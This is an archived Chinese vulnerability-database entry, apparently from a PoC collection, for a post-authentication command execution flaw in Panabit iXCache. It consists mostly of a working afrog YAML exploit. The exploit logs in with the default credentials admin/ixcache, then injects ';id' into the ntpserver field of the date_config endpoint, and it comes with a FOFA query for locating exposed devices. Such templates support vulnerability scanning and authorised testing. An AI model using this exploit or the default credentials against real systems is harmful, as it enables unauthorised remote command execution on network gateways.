---
title: 'panabit-ixcache-dateconfig-rce: Panabit iXCache date_config 后台命令执行'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit iXCache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-ixcache-dateconfig-rce.yaml
biupoc_url: https://poc.biu.life/ti/j-sxD3PtUZ6OwrvR5S0wGJAUnlprIXokq07gfmV9sI9PEhjxZ5-R4I4Cg0xYMPURcblLzDwWZlF8VHmSa1Dug4rtlnQoASOWjmw-lLJg-eTGl-6BbWPKTw7H_w
references:
- https://zhuanlan.zhihu.com/p/646610392
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/iot/Panabit-iXCache-date_config-%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1898460.html
- https://cn-sec.com/archives/1922739.html
- https://github.com/zan8in/pocwiki/blob/main/Panabit_iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://ddpoc.com/DVB-2025-10114.html
- https://github.com/laohuan12138/exp-collect/blob/main/panabit-ixcache-dateconfig-rce.py
---

# panabit-ixcache-dateconfig-rce: Panabit iXCache date_config 后台命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/j-sxD3PtUZ6OwrvR5S0wGJAUnlprIXokq07gfmV9sI9PEhjxZ5-R4I4Cg0xYMPURcblLzDwWZlF8VHmSa1Dug4rtlnQoASOWjmw-lLJg-eTGl-6BbWPKTw7H_w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit iXCache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="iXCache"

## PoC

```yaml
id: panabit-ixcache-dateconfig-rce

info:
  name: Panabit iXCache date_config 后台命令执行
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: title="iXCache"
  reference:
    - https://mp.weixin.qq.com/s/1sZc6YOrca3TiR1IX4fkiw
  tags: panabit,ixcache,rce
  created: 2023/07/31

rules:
  r0:
    request:
      method: POST
      path: /login/userverify.cgi
      body: username=admin&password=ixcache
    expression: response.status == 200 && response.body.bcontains(b"URL=/cgi-bin/monitor.cgi")
    output:
      search: '"Set-Cookie: (?P<cookie>.+)".bsubmatch(response.raw_header)'
      cookie: search["cookie"]
  r1:
    request:
      method: POST
      path: /cgi-bin/Maintain/date_config
      headers:
        Cookie: "{{cookie}}"
      body: ntpserver=0.0.0.0;id&year=2021&month=08&day=14&hour=17&minute=04&second=50&tz=Asiz&bcy=Shanghai&ifname=fxp1
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_panabit-ixcache-dateconfig-rce-panabit-ixcache-date-config-后台命令执行.yaml`](../../pocs/2025/2025_panabit-ixcache-dateconfig-rce-panabit-ixcache-date-config-后台命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-ixcache-dateconfig-rce.yaml
- https://zhuanlan.zhihu.com/p/646610392
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/iot/Panabit-iXCache-date_config-%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1898460.html
- https://cn-sec.com/archives/1922739.html
- https://github.com/zan8in/pocwiki/blob/main/Panabit_iXCache%E7%BD%91%E5%85%B3RCE%E6%BC%8F%E6%B4%9ECVE-2023-38646.md
- https://ddpoc.com/DVB-2025-10114.html
- https://github.com/laohuan12138/exp-collect/blob/main/panabit-ixcache-dateconfig-rce.py
